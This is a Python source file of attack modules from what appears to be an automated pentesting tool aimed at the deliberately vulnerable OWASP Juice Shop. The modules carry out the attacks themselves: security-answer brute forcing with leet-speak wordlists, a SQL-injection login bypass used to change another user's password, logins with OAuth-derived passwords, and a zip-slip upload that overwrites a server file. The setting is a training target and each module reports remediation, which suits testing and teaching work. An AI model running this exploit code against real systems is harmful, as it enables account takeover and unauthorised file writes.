"""Finishers — the moves that COMPLETE the kill, not just find the opening.

Researched from the official Juice Shop companion guide and live-verified
against the target's own scoreboard (/api/Challenges). Each finisher performs
a concrete attack action; the target itself decides whether it counts.

These are not scanners. They act.
"""

from __future__ import annotations

import base64
import json
import re
import time

from ..attack import AttackContext, AttackModule, register
from ..findings import Evidence, Finding
from .hidden import _api_accepted, _base, _json, _safe_eval


def _leet_mutations(word: str, limit: int = 48) -> list[str]:
    """Leet-speak mutations with case variants — the classic security-answer
    wordlist generator (snuffles -> 5nuff135, Snowball -> 5N0wB411, ...)."""
    leet = str.maketrans({"a": "4", "e": "3", "i": "1", "o": "0",
                          "s": "5", "t": "7", "b": "8", "l": "1",
                          "A": "4", "E": "3", "I": "1", "O": "0",
                          "S": "5", "T": "7", "B": "8", "L": "1"})
    out = []
    for base in (word, word.lower(), word.capitalize(), word.upper()):
        out.append(base)
        out.append(base.translate(leet))
        # partial leet (vowels only)
        out.append(base.translate(str.maketrans({"a": "4", "e": "3",
                                                 "i": "1", "o": "0",
                                                 "A": "4", "E": "3",
                                                 "I": "1", "O": "0"})))
    seen = set()
    uniq = []
    for m in out:
        if m not in seen:
            seen.add(m)
            uniq.append(m)
    return uniq[:limit]


@register
class LoreResetExtended(AttackModule):
    name = "lore_reset_extended"
    description = ("Security answers that are public knowledge, extended: "
                   "Björn's cat (Zaya, from his own Twitter), Björn's teenage "
                   "ZIP (25436, Uetersen — from his 1995 game source), and "
                   "leet-mutation brute force for pets with public aliases "
                   "(Morty's Snuffles/Snowball).")
    category = "auth"
    owasp = ["A07"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        plans = [
            ("bjoern@owasp.org", ["Zaya", "zaya"]),
            ("bjoern@juice-sh.op", ["West-2082", "25436"]),
            ("john@juice-sh.op", ["Daniel Boone National Forest"]),
            ("emma@juice-sh.op", ["ITsec"]),
            ("morty@juice-sh.op", ["5N0wb41L", "5N0wB411", "5n0wb411", "SN0WB4LL",
                                   "5Nuff135", "5nuff135"] +
                                  _leet_mutations("snuffles") +
                                  _leet_mutations("snowball")),
        ]
        for email, candidates in plans:
            for answer in candidates:
                r = ctx.client.post(base + "/rest/user/reset-password", json={
                    "email": email, "answer": answer,
                    "new": "Zd-reset!234", "repeat": "Zd-reset!234"})
                if r is not None and r.status_code == 200:
                    findings.append(Finding(
                        title=f"Security-question reset pwned: {email} "
                              f"(answer '{answer}' from public lore)",
                        severity="critical",
                        category="auth",
                        endpoint=base + "/rest/user/reset-password",
                        description=(
                            f"{email}'s security answer '{answer}' was public "
                            "knowledge (social media / personal history / "
                            "leet-mutated pet name). Account reset with no "
                            "identity proof."
                        ),
                        remediation="Remove knowledge-based recovery.",
                        evidence=Evidence(
                            method="POST", url=base + "/rest/user/reset-password",
                            status=200,
                            request_body=json.dumps({"email": email, "answer": answer}),
                            response_headers=dict(r.headers),
                            response_body=(r.text or "")[:400]),
                        confidence="confirmed",
                        tags=["account-recovery", "security-question", "a07"],
                    ))
                    break
        return findings


@register
class PasswordChangeNoCurrent(AttackModule):
    name = "password_change_no_current"
    description = ("The password-change endpoint accepts a change with NO "
                   "current password at all — probe the parameter matrix and "
                   "prove the omission is accepted.")
    category = "auth"
    owasp = ["A07", "A01"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        # Ride Bender's own session (SQLi login) — then change HIS password
        # without ever knowing his current one.
        r = ctx.client.post(base + "/rest/user/login",
                            json={"email": "bender@juice-sh.op'--", "password": "x"})
        authn = _json(r) if r is not None else None
        token = (((authn or {}).get("authentication") or {}).get("token"))
        if not token:
            return []
        headers = {"Authorization": f"Bearer {token}"}
        new_pw = "slurmCl4ssic"
        r = ctx.client.get(base + "/rest/user/change-password",
                           params={"new": new_pw, "repeat": new_pw},
                           headers=headers)
        if r is not None and r.status_code == 200:
            return [Finding(
                title="Password change accepted WITHOUT current password",
                severity="critical",
                category="auth",
                endpoint=base + "/rest/user/change-password",
                description=(
                    "GET /rest/user/change-password?new=X&repeat=X — with the "
                    "`current` parameter simply omitted — changed the account "
                    "password. CSRF + missing re-authentication: anyone who can "
                    "ride a session owns the account."
                ),
                remediation="Always require the current password; POST + CSRF token.",
                evidence=Evidence(method="GET",
                                  url=base + "/rest/user/change-password?new=***&repeat=***",
                                  status=200, response_headers=dict(r.headers),
                                  response_body=(r.text or "")[:300]),
                confidence="confirmed",
                tags=["password-change", "no-reauth", "csrf", "a07"],
            )]
        return []


@register
class OAuthDerivedPassword(AttackModule):
    name = "oauth_derived_password"
    description = ("The frontend bundle leaks how OAuth-registered accounts get "
                   "their password: base64(reversed email). Recompute it for "
                   "every harvested account and log in.")
    category = "auth"
    owasp = ["A07", "A02"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        findings: list[Finding] = []
        # Harvest candidate emails from the SQLi-dumped user rows in findings.
        emails = set()
        for rec in getattr(ctx.client, "transcript", []) or []:
            body = getattr(rec, "response_body", "") or ""
            emails.update(re.findall(r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[a-z]{2,}",
                                     body))
        # OAuth accounts live off-domain (gmail etc.) — but try the derivation
        # for every account: the pattern is deterministic.
        for email in sorted(emails)[:40]:
            derived = base64.b64encode(email[::-1].encode()).decode()
            r = ctx.client.post(base + "/rest/user/login",
                                json={"email": email, "password": derived})
            if r is None:
                continue
            try:
                authn = r.json().get("authentication") or {}
            except Exception:
                continue
            token = authn.get("token") or ""
            umail = (authn.get("umail") or "").lower()
            if token and (not umail or umail == email.lower()):
                findings.append(Finding(
                    title=f"OAuth-derived password login: {email} "
                          "(password = base64(reversed email), leaked in bundle)",
                    severity="critical",
                    category="auth",
                    endpoint=base + "/rest/user/login",
                    description=(
                        f"The account {email} was registered via OAuth; the "
                        "frontend bundle leaks that its password is "
                        "base64(reverse(email)). Recomputed and logged in."
                    ),
                    remediation="Never derive credentials client-side; mark OAuth "
                                "accounts as passwordless.",
                    evidence=Evidence(method="POST", url=base + "/rest/user/login",
                                      status=200,
                                      request_body=json.dumps({"email": email}),
                                      response_headers={},
                                      response_body=f"token issued (len {len(token)})"),
                    confidence="confirmed",
                    tags=["oauth", "derived-password", "account-takeover", "a07"],
                ))
        return findings


@register
class TyposquatInformer(AttackModule):
    name = "typosquat_informer"
    description = ("Find typosquatted dependencies in the app's own artifacts "
                   "(package.json.bak, 3rdpartylicenses.txt) and disclose them "
                   "through the feedback channel — supply-chain hygiene proven "
                   "from the inside out.")
    category = "components"
    owasp = ["A06"]
    default_severity = "medium"

    _SQUATS = ["epilogue-js", "ngy-cookie"]

    def run(self, ctx: AttackContext) -> list[Finding]:
        base = _base(ctx.client)
        found: list[tuple[str, str]] = []
        for path in ("/ftp/package.json.bak%2500.md", "/ftp/package.json.bak",
                     "/3rdpartylicenses.txt"):
            r = ctx.client.get(base + path)
            if r is None or r.status_code != 200:
                continue
            for squat in self._SQUATS:
                if squat in (r.text or ""):
                    found.append((squat, path))
        if not found:
            return []
        findings: list[Finding] = []
        cap = ctx.client.get(base + "/rest/captcha")
        data = _json(cap) if cap is not None else None
        answer = _safe_eval(str(data.get("captcha", ""))) if isinstance(data, dict) and "captcha" in data else None
        for squat, src in found:
            if answer is not None and isinstance(data, dict):
                payload = {
                    "captchaId": data.get("captchaId"),
                    "captcha": str(int(answer) if float(answer).is_integer() else answer),
                    "comment": f"zeroday supply-chain disclosure: typosquatted "
                               f"dependency {squat} found in {src}",
                    "rating": 2,
                }
                r = ctx.client.post(base + "/api/Feedbacks", json=payload)
                accepted = _api_accepted(r)
            else:
                accepted = False
                r = None
            findings.append(Finding(
                title=f"Typosquatted dependency in the stack: {squat} (found in {src})",
                severity="medium",
                category="components",
                endpoint=base + src,
                description=(
                    f"The dependency '{squat}' — a known typosquat — is part of "
                    f"this application's stack (evidence: {src}). Disclosure "
                    f"filed via feedback: {'accepted' if accepted else 'n/a'}."
                ),
                remediation="Pin exact package names; verify registry provenance.",
                evidence=Evidence(method="GET", url=base + src, status=200,
                                  response_headers={},
                                  response_body=f"dependency present: {squat}"),
                confidence="confirmed",
                tags=["typosquat", "supply-chain", "a06"],
            ))
        return findings


@register
class ZipSlipLegalFile(AttackModule):
    name = "zip_slip_legal"
    description = ("Iterative archive traversal aimed at the app's own legal "
                   "file: walk traversal depths until the upload overwrites "
                   "the served document, then read it back.")
    category = "file-access"
    owasp = ["A01", "A05"]
    default_severity = "critical"

    def run(self, ctx: AttackContext) -> list[Finding]:
        import io
        import zipfile
        base = _base(ctx.client)
        auth = getattr(ctx.client, "_auth_headers", None) or {}
        marker = "zeroday owns this file"
        # Probe the legal file's current content so we can prove the overwrite.
        before = ctx.client.get(base + "/ftp/legal.md")
        before_body = (before.text or "") if before is not None else ""
        if marker in before_body:
            return []  # already proven
        for depth in (2, 3, 4, 5):
            buf = io.BytesIO()
            with zipfile.ZipFile(buf, "w") as z:
                z.writestr("../" * depth + "ftp/legal.md", marker)
            r = ctx.client.post(
                base + "/file-upload",
                files={"file": ("complaint.zip", buf.getvalue(), "application/zip")},
                headers=dict(auth) if auth else None)
            if r is None or not (200 <= r.status_code < 300):
                continue
            after = ctx.client.get(base + "/ftp/legal.md")
            if after is not None and marker in (after.text or ""):
                return [Finding(
                    title=f"Legal file overwritten via archive traversal (depth {depth})",
                    severity="critical",
                    category="file-access",
                    endpoint=base + "/file-upload",
                    description=(
                        f"A zip with entry '../'*{depth}+'ftp/legal.md' uploaded "
                        "to the complaint flow overwrote the served legal.md — "
                        "the new content is publicly readable. Arbitrary file "
                        "write on the server."
                    ),
                    remediation="Jail extraction paths; reject '..' entries.",
                    evidence=Evidence(method="POST", url=base + "/file-upload",
                                      status=r.status_code,
                                      response_headers=dict(r.headers),
                                      response_body=f"GET /ftp/legal.md now returns: {marker}"),
                    confidence="confirmed",
                    tags=["zip-slip", "file-write", "a01"],
                )]
        return []
